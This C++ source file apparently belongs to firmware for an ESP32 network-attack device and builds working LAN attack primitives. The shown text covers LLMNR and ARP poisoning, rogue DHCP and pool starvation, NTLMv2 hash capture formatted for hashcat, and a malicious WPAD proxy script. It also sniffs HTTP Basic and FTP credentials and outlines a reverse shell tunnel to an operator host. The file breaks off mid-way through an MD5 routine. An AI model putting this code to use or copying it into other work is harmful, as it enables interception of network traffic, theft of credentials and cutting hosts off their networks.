#include "lan_attacks.h"

#include <cctype>
#include <cstdio>
#include <cstring>

// Implementation notes: see lan_attacks.h provenance block. All wire
// layouts are the public protocol specifications named there.

namespace redlan {
namespace {
void be16(std::vector<uint8_t> &f, uint16_t v) {
    f.push_back(static_cast<uint8_t>(v >> 8)); f.push_back(static_cast<uint8_t>(v & 0xFF));
}
void be32(std::vector<uint8_t> &f, uint32_t v) {
    for (int i = 3; i >= 0; --i) f.push_back(static_cast<uint8_t>(v >> (8 * i)));
}
void le16(std::vector<uint8_t> &f, uint16_t v) {
    f.push_back(static_cast<uint8_t>(v & 0xFF)); f.push_back(static_cast<uint8_t>(v >> 8));
}
std::string lower(std::string s) {
    for (auto &c : s) c = static_cast<char>(std::tolower(static_cast<unsigned char>(c)));
    return s;
}
void dns_name(std::vector<uint8_t> &f, const std::string &name) {
    std::size_t pos = 0;
    while (pos < name.size()) {
        std::size_t dot = name.find('.', pos);
        std::string lab = name.substr(pos, dot == std::string::npos ? dot : dot - pos);
        if (lab.empty()) break;
        f.push_back(static_cast<uint8_t>(lab.size()));
        f.insert(f.end(), lab.begin(), lab.end());
        if (dot == std::string::npos) break;
        pos = dot + 1;
    }
    f.push_back(0);
}
std::string hex_of(const std::string &s) {
    static const char *k = "0123456789abcdef";
    std::string out;
    for (unsigned char c : s) { out += k[c >> 4]; out += k[c & 15]; }
    return out;
}
}  // namespace

// ---------- IPv4 helpers ----------
bool parse_ipv4(const std::string &s, uint8_t out[4]) {
    int parts = 0; std::size_t pos = 0;
    while (pos <= s.size() && parts < 4) {
        std::size_t dot = s.find('.', pos);
        std::string tok = s.substr(pos, dot == std::string::npos ? dot : dot - pos);
        if (tok.empty() || tok.size() > 3) return false;
        int v = 0;
        for (char c : tok) { if (!std::isdigit(static_cast<unsigned char>(c))) return false; v = v * 10 + (c - '0'); }
        if (v > 255) return false;
        out[parts++] = static_cast<uint8_t>(v);
        if (dot == std::string::npos) break;
        pos = dot + 1;
    }
    return parts == 4;
}
std::string ipv4_str(const uint8_t ip[4]) {
    char b[16];
    std::snprintf(b, sizeof(b), "%u.%u.%u.%u", ip[0], ip[1], ip[2], ip[3]);
    return b;
}
uint32_t ipv4_u32(const uint8_t ip[4]) {
    return (static_cast<uint32_t>(ip[0]) << 24) | (ip[1] << 16) | (ip[2] << 8) | ip[3];
}
void u32_ipv4(uint32_t v, uint8_t out[4]) {
    out[0] = static_cast<uint8_t>(v >> 24); out[1] = static_cast<uint8_t>(v >> 16);
    out[2] = static_cast<uint8_t>(v >> 8); out[3] = static_cast<uint8_t>(v);
}
bool same_subnet(const uint8_t a[4], const uint8_t b[4], const uint8_t mask[4]) {
    return (ipv4_u32(a) & ipv4_u32(mask)) == (ipv4_u32(b) & ipv4_u32(mask));
}
std::vector<std::array<uint8_t, 4>> subnet_hosts(const uint8_t ip[4],
                                                 const uint8_t mask[4],
                                                 std::size_t cap) {
    std::vector<std::array<uint8_t, 4>> out;
    uint32_t m = ipv4_u32(mask), net = ipv4_u32(ip) & m, bcast = net | ~m;
    for (uint32_t h = net + 1; h < bcast && out.size() < cap; ++h) {
        std::array<uint8_t, 4> a; u32_ipv4(h, a.data());
        out.push_back(a);
    }
    return out;
}
uint16_t ip_checksum(const uint8_t *data, std::size_t len) {
    uint32_t sum = 0;
    for (std::size_t i = 0; i + 1 < len; i += 2)
        sum += static_cast<uint16_t>((data[i] << 8) | data[i + 1]);
    if (len & 1) sum += static_cast<uint16_t>(data[len - 1] << 8);
    while (sum >> 16) sum = (sum & 0xFFFF) + (sum >> 16);
    return static_cast<uint16_t>(~sum);
}
std::string mac_str(const uint8_t m[6]) {
    char b[18];
    std::snprintf(b, sizeof(b), "%02x:%02x:%02x:%02x:%02x:%02x", m[0], m[1], m[2], m[3], m[4], m[5]);
    return b;
}
void next_mac(uint8_t mac[6], uint32_t &rng) {
    rng ^= rng << 13; rng ^= rng >> 17; rng ^= rng << 5;
    mac[0] = 0x02;  // locally administered, unicast
    mac[1] = static_cast<uint8_t>(rng >> 8);
    mac[2] = static_cast<uint8_t>(rng >> 16);
    rng ^= rng << 13; rng ^= rng >> 17; rng ^= rng << 5;
    mac[3] = static_cast<uint8_t>(rng);
    mac[4] = static_cast<uint8_t>(rng >> 8);
    mac[5] = static_cast<uint8_t>(rng >> 16);
    if (mac[5] == 0) mac[5] = 1;
}

// ---------- M149 / M148 / M150 ----------
std::vector<uint8_t> build_arp_request(const uint8_t my_mac[6], const uint8_t my_ip[4],
                                       const uint8_t target_ip[4]) {
    std::vector<uint8_t> f;
    const uint8_t bcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    f.insert(f.end(), bcast, bcast + 6);
    f.insert(f.end(), my_mac, my_mac + 6);
    be16(f, 0x0806);
    be16(f, 1); f.push_back(0x08); f.push_back(0x00);  // htype, ptype IPv4
    f.push_back(6); f.push_back(4);
    be16(f, 1);  // request
    f.insert(f.end(), my_mac, my_mac + 6);
    f.insert(f.end(), my_ip, my_ip + 4);
    const uint8_t zero[6] = {};
    f.insert(f.end(), zero, zero + 6);
    f.insert(f.end(), target_ip, target_ip + 4);
    return f;
}
bool parse_arp_reply(const uint8_t *pkt, std::size_t len,
                     uint8_t mac_out[6], uint8_t ip_out[4]) {
    if (len < 42) return false;
    if (pkt[12] != 0x08 || pkt[13] != 0x06) return false;
    if (pkt[20] != 0 || pkt[21] != 2) return false;  // opcode reply
    std::memcpy(mac_out, pkt + 22, 6);
    std::memcpy(ip_out, pkt + 28, 4);
    return true;
}
std::vector<uint8_t> build_icmp_echo(const uint8_t my_ip[4], const uint8_t dst_ip[4],
                                     uint16_t id, uint16_t seq) {
    std::vector<uint8_t> icmp = {8, 0, 0, 0};
    be16(icmp, id); be16(icmp, seq);
    for (int i = 0; i < 8; ++i) icmp.push_back(static_cast<uint8_t>('a' + i));
    uint16_t c = ip_checksum(icmp.data(), icmp.size());
    icmp[2] = static_cast<uint8_t>(c >> 8); icmp[3] = static_cast<uint8_t>(c & 0xFF);
    std::vector<uint8_t> f;
    f.push_back(0x45); f.push_back(0);
    be16(f, static_cast<uint16_t>(20 + icmp.size()));
    be16(f, 0); be16(f, 0);
    f.push_back(64); f.push_back(1);
    be16(f, 0);
    f.insert(f.end(), my_ip, my_ip + 4);
    f.insert(f.end(), dst_ip, dst_ip + 4);
    uint16_t hc = ip_checksum(f.data(), f.size());
    f[10] = static_cast<uint8_t>(hc >> 8); f[11] = static_cast<uint8_t>(hc & 0xFF);
    f.insert(f.end(), icmp.begin(), icmp.end());
    return f;
}
const std::vector<PortInfo> &common_ports() {
    static const std::vector<PortInfo> k = {
        {21, "ftp"}, {22, "ssh"}, {23, "telnet"}, {53, "dns"}, {80, "http"},
        {443, "https"}, {445, "smb"}, {554, "rtsp"}, {1883, "mqtt"},
        {3306, "mysql"}, {502, "modbus"}, {8080, "http-alt"}, {9100, "jetdirect"},
    };
    return k;
}
const char *service_name(uint16_t port) {
    for (const auto &p : common_ports()) if (p.port == port) return p.service;
    return "unknown";
}

// ---------- M282 / M283 ----------
std::vector<uint8_t> build_dns_query(uint16_t id, const std::string &name, uint16_t qtype) {
    std::vector<uint8_t> f;
    be16(f, id); be16(f, 0x0100);  // RD
    be16(f, 1); be16(f, 0); be16(f, 0); be16(f, 0);
    dns_name(f, name);
    be16(f, qtype); be16(f, 1);
    return f;
}
std::vector<uint8_t> build_mdns_query(const std::string &service) {
    auto f = build_dns_query(0, service + "._tcp.local", 12);  // PTR
    f[2] = 0; f[3] = 0;  // mDNS: no RD
    return f;
}
std::vector<uint8_t> build_nbns_query(const std::string &name) {
    // NetBIOS first-level encoding of a padded 16-byte name.
    std::string padded = name.substr(0, 15);
    while (padded.size() < 15) padded += ' ';
    padded += '\0';
    std::string enc;
    for (unsigned char c : padded) {
        enc += static_cast<char>('A' + (c >> 4));
        enc += static_cast<char>('A' + (c & 15));
    }
    std::vector<uint8_t> f;
    be16(f, 0x8001); be16(f, 0); be16(f, 1); be16(f, 0); be16(f, 0); be16(f, 0);
    f.push_back(32);
    f.insert(f.end(), enc.begin(), enc.end());
    f.push_back(0);
    be16(f, 0x0020); be16(f, 1);  // NB query
    return f;
}
std::vector<uint8_t> build_snmp_get(const std::string &community,
                                    const std::vector<uint32_t> &oid) {
    // Minimal BER: SEQUENCE { version, community, GetRequest PDU }.
    std::vector<uint8_t> varbind;
    varbind.push_back(0x30); varbind.push_back(0);  // patched below
    std::vector<uint8_t> oidb = {0x06, 0};
    std::vector<uint8_t> sub = {static_cast<uint8_t>(oid[0] * 40 + (oid.size() > 1 ? oid[1] : 0))};
    for (std::size_t i = 2; i < oid.size(); ++i) {
        uint32_t v = oid[i]; uint8_t tmp[5]; int n = 0;
        tmp[n++] = static_cast<uint8_t>(v & 0x7F); v >>= 7;
        while (v) { tmp[n++] = static_cast<uint8_t>(0x80 | (v & 0x7F)); v >>= 7; }
        for (int j = n - 1; j >= 0; --j) sub.push_back(tmp[j]);
    }
    oidb[1] = static_cast<uint8_t>(sub.size());
    oidb.insert(oidb.end(), sub.begin(), sub.end());
    varbind.insert(varbind.end(), oidb.begin(), oidb.end());
    varbind.push_back(0x05); varbind.push_back(0x00);  // NULL value
    varbind[1] = static_cast<uint8_t>(varbind.size() - 2);
    std::vector<uint8_t> pdu = {0xA0, 0, 0x02, 0x01, 0x01, 0x02, 0x01, 0x00, 0x02, 0x01, 0x00};
    pdu.insert(pdu.end(), varbind.begin(), varbind.end());
    pdu[1] = static_cast<uint8_t>(pdu.size() - 2);
    std::vector<uint8_t> f = {0x30, 0, 0x02, 0x01, 0x00, 0x04,
                              static_cast<uint8_t>(community.size())};
    f.insert(f.end(), community.begin(), community.end());
    f.insert(f.end(), pdu.begin(), pdu.end());
    f[1] = static_cast<uint8_t>(f.size() - 2);
    return f;
}
std::string passive_name_from_packet(const uint8_t *pkt, std::size_t len) {
    // Heuristic used by the sniffer: a DNS-shaped name (length-prefixed
    // printable labels) in the first 128 bytes. Returns dotted name.
    for (std::size_t off = 0; off + 4 < len && off < 128; ++off) {
        uint8_t l = pkt[off];
        if (l < 3 || l > 32) continue;
        if (off + 1 + l >= len) continue;
        bool ok = true;
        for (std::size_t i = 0; i < l; ++i) {
            char c = static_cast<char>(pkt[off + 1 + i]);
            if (!(std::isalnum(static_cast<unsigned char>(c)) || c == '-' || c == '_')) { ok = false; break; }
        }
        if (!ok) continue;
        uint8_t l2 = pkt[off + 1 + l];
        if (l2 >= 3 && l2 <= 16 && off + 1 + l + 1 + l2 < len) {
            std::string n(reinterpret_cast<const char *>(pkt + off + 1), l);
            n += ".";
            n += std::string(reinterpret_cast<const char *>(pkt + off + 1 + l + 1), l2);
            if (n.find("local") != std::string::npos || n.find("lan") != std::string::npos)
                return n;
        }
    }
    return "";
}
std::string parse_http_banner(const uint8_t *data, std::size_t len) {
    std::string s(reinterpret_cast<const char *>(data), len);
    std::size_t p = lower(s).find("server:");
    if (p == std::string::npos) return "";
    std::size_t e = s.find('\r', p);
    std::string v = s.substr(p + 7, e == std::string::npos ? e : e - (p + 7));
    std::size_t b = v.find_first_not_of(" \t");
    return b == std::string::npos ? "" : v.substr(b);
}

// ---------- M371 / M602 / UPnP ----------
std::vector<uint8_t> build_ssdp_search(const char *st) {
    std::string s = "M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\n"
                    "MAN: \"ssdp:discover\"\r\nMX: 2\r\nST: ";
    s += st; s += "\r\n\r\n";
    return std::vector<uint8_t>(s.begin(), s.end());
}
bool parse_ssdp_response(const std::string &text, std::string &location, std::string &st_out) {
    std::string low = lower(text);
    std::size_t lp = low.find("location:");
    if (lp == std::string::npos) return false;
    std::size_t e = text.find('\r', lp);
    location = text.substr(lp + 9, e == std::string::npos ? e : e - (lp + 9));
    std::size_t b = location.find_first_not_of(" \t");
    if (b) location = location.substr(b);
    std::size_t sp = low.find("\nst:");
    st_out = "";
    if (sp != std::string::npos) {
        std::size_t e2 = text.find('\r', sp + 4);
        st_out = text.substr(sp + 4, e2 == std::string::npos ? e2 : e2 - (sp + 4));
        std::size_t b2 = st_out.find_first_not_of(" \t");
        if (b2) st_out = st_out.substr(b2);
    }
    return !location.empty();
}
std::string dial_app_url(const std::string &location_base, const std::string &app) {
    std::string base = location_base;
    while (!base.empty() && base.back() == '/') base.pop_back();
    return base + "/apps/" + app;
}
namespace {
std::string soap_envelope(const char *action, const std::string &args) {
    std::string s = "<?xml version=\"1.0\"?>\r\n"
        "<s:Envelope xmlns:s=\"http://schemas.xmlsoap.org/soap/envelope/\" "
        "s:encodingStyle=\"http://schemas.xmlsoap.org/soap/encoding/\">"
        "<s:Body><u:";
    s += action;
    s += " xmlns:u=\"urn:schemas-upnp-org:service:WANIPConnection:1\">";
    s += args;
    s += "</u:"; s += action; s += "></s:Body></s:Envelope>";
    return s;
}
}  // namespace
std::string upnp_add_port_mapping(const std::string &control_url_path,
                                  uint16_t ext_port, const std::string &int_ip,
                                  uint16_t int_port, const std::string &desc) {
    (void)control_url_path;
    std::string args = "<NewRemoteHost></NewRemoteHost><NewExternalPort>" +
        std::to_string(ext_port) + "</NewExternalPort><NewProtocol>TCP</NewProtocol>"
        "<NewInternalPort>" + std::to_string(int_port) + "</NewInternalPort>"
        "<NewInternalClient>" + int_ip + "</NewInternalClient><NewEnabled>1</NewEnabled>"
        "<NewPortMappingDescription>" + desc + "</NewPortMappingDescription>"
        "<NewLeaseDuration>0</NewLeaseDuration>";
    return soap_envelope("AddPortMapping", args);
}
std::string upnp_list_mappings_request(const std::string &control_url_path) {
    (void)control_url_path;
    return soap_envelope("GetGenericPortMappingEntry",
                         "<NewPortMappingIndex>0</NewPortMappingIndex>");
}

// ---------- M441 LDAP ----------
std::vector<uint8_t> build_ldap_search(const std::string &base_dn) {
    // BER: SEQUENCE { msgID=1, SearchRequest [APPLICATION 3] } — a
    // base-object, whole-subtree search with a presence filter.
    std::vector<uint8_t> body;
    body.push_back(0x0A); body.push_back(0x01); body.push_back(0x00);  // scope base
    body.push_back(0x0A); body.push_back(0x01); body.push_back(0x00);  // deref never
    body.push_back(0x02); body.push_back(0x01); body.push_back(0x00);  // sizeLimit 0
    body.push_back(0x02); body.push_back(0x01); body.push_back(0x00);  // timeLimit 0
    body.push_back(0x01); body.push_back(0x01); body.push_back(0x00);  // typesOnly false
    body.push_back(0x87); body.push_back(0x0B);                         // filter: present objectClass
    const char *oc = "objectClass";
    body.insert(body.end(), oc, oc + 11);
    body.push_back(0x30); body.push_back(0x00);                         // attributes: none requested
    std::vector<uint8_t> sr = {0x63, static_cast<uint8_t>(body.size() + base_dn.size() + 2),
                               0x04, static_cast<uint8_t>(base_dn.size())};
    sr.insert(sr.end(), base_dn.begin(), base_dn.end());
    sr.insert(sr.end(), body.begin(), body.end());
    std::vector<uint8_t> f = {0x30, static_cast<uint8_t>(sr.size() + 3),
                              0x02, 0x01, 0x01};
    f.insert(f.end(), sr.begin(), sr.end());
    return f;
}
bool ldap_is_search_done(const uint8_t *pkt, std::size_t len) {
    // Parse the envelope: SEQUENCE, messageID INTEGER, then the
    // protocolOp tag — SearchResultDone is [APPLICATION 5] (0x65).
    // (A raw byte scan would false-positive on 0x65 inside strings.)
    if (len < 6 || pkt[0] != 0x30) return false;
    std::size_t off = 1;
    if (pkt[off] & 0x80) off += 1 + (pkt[off] & 0x7F); else off += 1;  // length
    if (off + 2 >= len || pkt[off] != 0x02) return false;             // INTEGER tag
    off += 2 + pkt[off + 1];                                          // skip value
    return off < len && pkt[off] == 0x65;
}

// ---------- M82 Responder ----------
bool should_poison(PoisonProto p, const std::string &queried_name,
                   const std::vector<std::string> &deny_list) {
    (void)p;
    std::string q = lower(queried_name);
    for (const auto &d : deny_list) if (q == lower(d)) return false;
    return !q.empty();
}
const char *poison_proto_name(PoisonProto p) {
    switch (p) {
        case PoisonProto::kLlmnr: return "LLMNR";
        case PoisonProto::kNbns: return "NBT-NS";
        case PoisonProto::kMdns: return "mDNS";
        case PoisonProto::kDhcpV6: return "DHCPv6";
        case PoisonProto::kWpad: return "WPAD";
    }
    return "?";
}
std::vector<uint8_t> build_llmnr_response(uint16_t id, const std::string &name,
                                          const uint8_t my_ip[4]) {
    std::vector<uint8_t> f;
    be16(f, id); be16(f, 0x8000);  // response, authoritative-ish flags
    be16(f, 1); be16(f, 1); be16(f, 0); be16(f, 0);
    dns_name(f, name);
    be16(f, 1); be16(f, 1);        // question A/IN
    dns_name(f, name);
    be16(f, 1); be16(f, 1);
    be32(f, 30);                   // TTL
    be16(f, 4);
    f.insert(f.end(), my_ip, my_ip + 4);
    return f;
}
namespace {
bool read_field(const uint8_t *blob, std::size_t len, std::size_t off_at,
                std::string &out) {
    if (off_at + 4 > len) return false;
    uint32_t flen = blob[off_at] | (blob[off_at + 1] << 8);
    uint32_t foff = blob[off_at + 2] | (blob[off_at + 3] << 8);
    if (foff + flen > len) return false;
    out.clear();
    for (uint32_t i = 0; i + 1 < flen; i += 2)  // UTF-16LE -> ASCII best-effort
        out += static_cast<char>(blob[foff + i]);
    return true;
}
}  // namespace
NtlmInfo parse_ntlm_type3(const uint8_t *blob, std::size_t len) {
    NtlmInfo info;
    if (len < 64) return info;
    if (std::memcmp(blob, "NTLMSSP\0", 8) != 0) return info;
    uint32_t type = blob[8] | (blob[9] << 8) | (blob[10] << 16) |
                    (static_cast<uint32_t>(blob[11]) << 24);
    if (type != 3) return info;
    info.ok = read_field(blob, len, 28, info.domain) &&
              read_field(blob, len, 36, info.user) &&
              read_field(blob, len, 44, info.workstation);
    return info;
}
std::string hashcat_ntlmv2(const NtlmInfo &i, const std::string &challenge_hex,
                           const std::string &response_hex) {
    if (!i.ok) return "";
    return i.user + "::" + i.domain + ":" + challenge_hex + ":" + response_hex;
}
std::string wpad_dat_body(const std::string &proxy_host, uint16_t proxy_port) {
    return "function FindProxyForURL(url, host) { return \"PROXY " + proxy_host +
           ":" + std::to_string(proxy_port) + "\"; }";
}
bool sinkhole_answers(const std::string &qname,
                      const std::vector<std::string> &block_list) {
    std::string q = lower(qname);
    for (const auto &b : block_list) {
        std::string bb = lower(b);
        if (q == bb || (q.size() > bb.size() && q.compare(q.size() - bb.size(), bb.size(), bb) == 0 &&
                        q[q.size() - bb.size() - 1] == '.'))
            return true;
    }
    return false;
}
std::string tls_sni_from_client_hello(const uint8_t *pkt, std::size_t len) {
    // Search the raw record for the server_name extension shape:
    // 00 00 (type) + len + list len + 00 (host_name) + name len + name.
    for (std::size_t i = 0; i + 9 < len; ++i) {
        if (pkt[i] == 0x00 && pkt[i + 1] == 0x00) {
            uint16_t ext_len = static_cast<uint16_t>((pkt[i + 2] << 8) | pkt[i + 3]);
            if (ext_len < 5 || i + 4 + ext_len > len) continue;
            if (pkt[i + 6] != 0x00) continue;
            uint16_t nl = static_cast<uint16_t>((pkt[i + 7] << 8) | pkt[i + 8]);
            if (nl == 0 || i + 9 + nl > len) continue;
            std::string name(reinterpret_cast<const char *>(pkt + i + 9), nl);
            bool ok = true;
            for (char c : name)
                if (!(std::isalnum(static_cast<unsigned char>(c)) || c == '.' || c == '-')) ok = false;
            if (ok && name.find('.') != std::string::npos) return name;
        }
    }
    return "";
}
bool http_basic_auth(const std::string &headers, std::string &user, std::string &pass) {
    std::string low = lower(headers);
    std::size_t p = low.find("authorization: basic ");
    if (p == std::string::npos) return false;
    std::size_t e = headers.find('\r', p);
    std::string b64 = headers.substr(p + 21, e == std::string::npos ? e : e - (p + 21));
    static const char *kT = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    std::string dec; uint32_t val = 0; int bits = -8;
    for (char c : b64) {
        const char *q = std::strchr(kT, c);
        if (!q) break;
        val = (val << 6) | static_cast<uint32_t>(q - kT); bits += 6;
        if (bits >= 0) { dec += static_cast<char>((val >> bits) & 0xFF); bits -= 8; }
    }
    std::size_t colon = dec.find(':');
    if (colon == std::string::npos) return false;
    user = dec.substr(0, colon); pass = dec.substr(colon + 1);
    return true;
}
bool ftp_cred_line(const std::string &line, std::string &verb, std::string &value) {
    std::string up;
    for (char c : line) up += static_cast<char>(std::toupper(static_cast<unsigned char>(c)));
    if (up.rfind("USER ", 0) == 0) { verb = "USER"; value = line.substr(5); return true; }
    if (up.rfind("PASS ", 0) == 0) { verb = "PASS"; value = line.substr(5); return true; }
    return false;
}
std::vector<std::string> ssdp_poison_plan() {
    return {"listen for M-SEARCH on 239.255.255.250:1900",
            "answer with LOCATION pointing at this device (M435)",
            "serve a fake device description naming the spoofed service",
            "log requesting hosts; stop on hold-release"};
}

// ---------- M83 SMB ----------
std::vector<uint8_t> build_smb2_negotiate() {
    std::vector<uint8_t> f(64, 0);
    const uint8_t sig[8] = {0xFE, 'S', 'M', 'B', 0x40, 0, 0, 0};
    std::memcpy(f.data(), sig, 8);
    f[8] = 64;              // header length (LE u16 at 8..9)
    f[24] = 0; f[25] = 0;   // command NEGOTIATE = 0
    // Body: structure size 36, dialect count 3 (2.0.2, 2.1, 3.0):
    // size(2) count(2) security-mode(2) reserved(2) capabilities(4)
    // GUID(16) context-offset(4) context-count(2) reserved2(2) = 36.
    std::vector<uint8_t> body = {36, 0, 3, 0, 1, 0, 0, 0};
    body.insert(body.end(), 4, 0);    // capabilities
    body.insert(body.end(), 16, 0);   // client GUID zeros
    body.insert(body.end(), 8, 0);    // negotiate-context fields (unused pre-3.1.1)
    const uint16_t dialects[3] = {0x0202, 0x0210, 0x0300};
    for (uint16_t d : dialects) le16(body, d);
    f.insert(f.end(), body.begin(), body.end());
    return f;
}
bool parse_smb2_negotiate_resp(const uint8_t *pkt, std::size_t len, uint16_t &dialect_out) {
    if (len < 72) return false;
    if (!(pkt[0] == 0xFE && pkt[1] == 'S' && pkt[2] == 'M' && pkt[3] == 'B')) return false;
    // DialectRevision sits at body offset 4 (after StructureSize +
    // SecurityMode), header 64 + 4.
    dialect_out = static_cast<uint16_t>(pkt[64 + 4] | (pkt[64 + 5] << 8));
    return true;
}
std::vector<std::string> smb_findings(bool null_session_ok, bool smb1_enabled,
                                      bool signing_required) {
    std::vector<std::string> out;
    if (null_session_ok) out.push_back("M83: null session allowed - share enumeration open");
    if (smb1_enabled) out.push_back("M83: SMBv1 enabled - legacy dialect, EternalBlue class surface");
    if (!signing_required) out.push_back("M83: SMB signing not required - relay surface (pair with M82)");
    if (out.empty()) out.push_back("M83: no findings - signing required, no null session, no SMBv1");
    return out;
}
std::vector<uint32_t> snmp_walk_next_oid(const std::vector<uint32_t> &oid) {
    auto next = oid;
    if (!next.empty()) next.back() += 1;
    return next;
}

// ---------- M199 chain ----------
namespace {
std::vector<uint8_t> dhcp_base(uint8_t op, const uint8_t mac[6], uint32_t xid) {
    std::vector<uint8_t> f;
    f.push_back(op); f.push_back(1); f.push_back(6); f.push_back(0);
    be32(f, xid);
    be16(f, 0); be16(f, 0x8000);
    f.insert(f.end(), 16, 0);  // ciaddr..giaddr
    f.insert(f.end(), mac, mac + 6);
    f.insert(f.end(), 10, 0);  // chaddr padding
    f.insert(f.end(), 64, 0);  // sname
    f.insert(f.end(), 128, 0); // file
    be32(f, 0x63825363);       // magic cookie
    return f;
}
void dhcp_opt(std::vector<uint8_t> &f, uint8_t code, const uint8_t *v, std::size_t n) {
    f.push_back(code); f.push_back(static_cast<uint8_t>(n));
    f.insert(f.end(), v, v + n);
}
}  // namespace
std::vector<uint8_t> build_dhcp_discover(const uint8_t mac[6], uint32_t xid) {
    auto f = dhcp_base(1, mac, xid);
    const uint8_t t = 1;
    dhcp_opt(f, 53, &t, 1);
    const uint8_t prl[4] = {1, 3, 6, 15};
    dhcp_opt(f, 55, prl, 4);
    f.push_back(255);
    return f;
}
std::vector<uint8_t> build_dhcp_offer(const uint8_t server_ip[4],
                                      const uint8_t client_mac[6], uint32_t xid,
                                      const uint8_t offered_ip[4],
                                      const uint8_t gateway_ip[4],
                                      const uint8_t dns_ip[4]) {
    auto f = dhcp_base(2, client_mac, xid);
    std::memcpy(f.data() + 16, offered_ip, 4);   // yiaddr
    std::memcpy(f.data() + 20, server_ip, 4);    // siaddr
    const uint8_t t = 2;
    dhcp_opt(f, 53, &t, 1);
    dhcp_opt(f, 54, server_ip, 4);
    const uint8_t lease[4] = {0x00, 0x01, 0x51, 0x80};  // 86400 s
    dhcp_opt(f, 51, lease, 4);
    const uint8_t mask[4] = {255, 255, 255, 0};
    dhcp_opt(f, 1, mask, 4);
    dhcp_opt(f, 3, gateway_ip, 4);
    dhcp_opt(f, 6, dns_ip, 4);
    f.push_back(255);
    return f;
}
std::vector<uint8_t> build_gratuitous_arp(const uint8_t spoof_ip[4],
                                          const uint8_t my_mac[6],
                                          const uint8_t target_ip[4],
                                          const uint8_t target_mac[6]) {
    std::vector<uint8_t> f;
    f.insert(f.end(), target_mac, target_mac + 6);
    f.insert(f.end(), my_mac, my_mac + 6);
    be16(f, 0x0806);
    be16(f, 1); f.push_back(0x08); f.push_back(0x00);
    f.push_back(6); f.push_back(4);
    be16(f, 2);  // reply (unsolicited = poisoning primitive)
    f.insert(f.end(), my_mac, my_mac + 6);
    f.insert(f.end(), spoof_ip, spoof_ip + 4);
    f.insert(f.end(), target_mac, target_mac + 6);
    f.insert(f.end(), target_ip, target_ip + 4);
    return f;
}
const std::vector<ChainStep> &hijack_chain_plan() {
    static const std::vector<ChainStep> k = {
        {"M199", "starve the real DHCP pool with unique-MAC discovers"},
        {"M422", "answer discovers as rogue DHCP (STA mode)"},
        {"M423", "or run the rogue AP variant with its own SSID"},
        {"M424", "hand out this device as DNS in the rogue offer"},
        {"M196", "gratuitous-ARP the gateway identity to hold the flow"},
        {"M425", "chain complete: traffic transits this device (log + verdict)"},
    };
    return k;
}
std::vector<ChainStep> netcut_plan() {
    return {{"M197", "ARP-poison the target with an unreachable gateway MAC"},
            {"M198", "target loses off-subnet reachability (NetCut effect)"},
            {"M197", "restore with correct gratuitous ARP on stop"}};
}
std::size_t starvation_batch(std::size_t pool_remaining, std::size_t batch_cap) {
    return pool_remaining < batch_cap ? pool_remaining : batch_cap;
}

// ---------- M202 clients ----------
std::string ssh_client_ident() { return "SSH-2.0-CTF_ESP32_1.0"; }
bool parse_ssh_server_banner(const std::string &line, std::string &version_out) {
    if (line.rfind("SSH-", 0) != 0) return false;
    std::size_t e = line.find('\r');
    version_out = line.substr(0, e == std::string::npos ? e : e);
    return true;
}
std::vector<uint8_t> telnet_negotiation() {
    // IAC WILL ECHO, IAC WILL SUPPRESS-GO-AHEAD, IAC DO TERMINAL-TYPE.
    return {0xFF, 0xFB, 0x01, 0xFF, 0xFB, 0x03, 0xFF, 0xFD, 0x18};
}
std::vector<uint8_t> build_socks4_connect(const uint8_t dst_ip[4], uint16_t port,
                                          const std::string &user) {
    std::vector<uint8_t> f = {4, 1};
    be16(f, port);
    f.insert(f.end(), dst_ip, dst_ip + 4);
    f.insert(f.end(), user.begin(), user.end());
    f.push_back(0);
    return f;
}
bool socks4_granted(const uint8_t *resp, std::size_t len) {
    return len >= 8 && resp[1] == 90;
}
std::vector<uint8_t> build_wireguard_init(const uint8_t sender_index[4]) {
    std::vector<uint8_t> f(148, 0);
    f[0] = 1;  // message type: initiation
    std::memcpy(f.data() + 4, sender_index, 4);
    // Remaining fields (ephemeral key, encrypted static/timestamp,
    // MACs) are zero-filled in the layout plan; real key exchange is
    // bench-owed behind the adapter, never faked here.
    return f;
}
std::vector<uint8_t> build_modbus_read(uint16_t txn, uint8_t unit, uint16_t addr,
                                       uint16_t count) {
    std::vector<uint8_t> f;
    be16(f, txn); be16(f, 0); be16(f, 6);
    f.push_back(unit); f.push_back(3);
    be16(f, addr); be16(f, count);
    return f;
}
bool parse_modbus_read_resp(const uint8_t *pkt, std::size_t len,
                            std::vector<uint16_t> &regs_out) {
    if (len < 9) return false;
    if (pkt[7] != 3) return false;
    uint8_t bc = pkt[8];
    if (len < 9u + bc) return false;
    regs_out.clear();
    for (std::size_t i = 0; i + 1 < bc; i += 2)
        regs_out.push_back(static_cast<uint16_t>((pkt[9 + i] << 8) | pkt[9 + i + 1]));
    return true;
}
std::vector<ChainStep> reverse_tunnel_plan() {
    return {{"M420", "open outbound TCP to the operator host (bypasses inbound NAT)"},
            {"M420", "multiplex shell channel over the tunnel"},
            {"M420", "heartbeat + auto-reconnect plan; kill switch on hold-release"}};
}
std::vector<ChainStep> tcp_client_plan() {
    return {{"M203", "TCP client: connect, banner-grab, scripted send lines"},
            {"M204", "TCP listener: bind, log first bytes per peer, banner reply"}};
}

// ---------- M426 HoneyPot ----------
const std::vector<HoneyService> &honeypot_services() {
    static const std::vector<HoneyService> k = {
        {23, "telnet", "Login: "},                       // M607 fake Telnet
        {22, "ssh", "SSH-2.0-OpenSSH_8.9"},
        {80, "http", "HTTP/1.1 200 OK\r\nServer: Apache"},
        {21, "ftp", "220 FTP server ready"},
    };
    return k;
}
bool HoneyLog::add(const std::string &e) {
    if (entries.size() >= kCap) return false;
    entries.push_back(e);
    return true;
}

// ---------- M433 SIP (MD5 per RFC 1321) ----------
namespace {
struct Md5 {
    uint32_t a = 0x67452301, b = 0xefcdab89, c = 0x98badcfe, d = 0x10325476;
    std::vector<uint8_t> buf;
    uint64_t total = 0;
    static uint32_t rol(uint32_t x, int n) { return (x << n) | (x >> (32 - n)); }
    void block(const uint8_t *p) {
        static const uint32_t K[64] = {
            0xd76aa478,0xe8c7b756,0x242070db,0xc1bdceee,0xf57c0faf,0x4787c62a,0xa8304613,0xfd469501,
            0x698098d8,0x8b44f7af,0xffff5bb1,0x895cd7be,0x6b901122,0xfd987193,0xa679438e,0x49b40821,
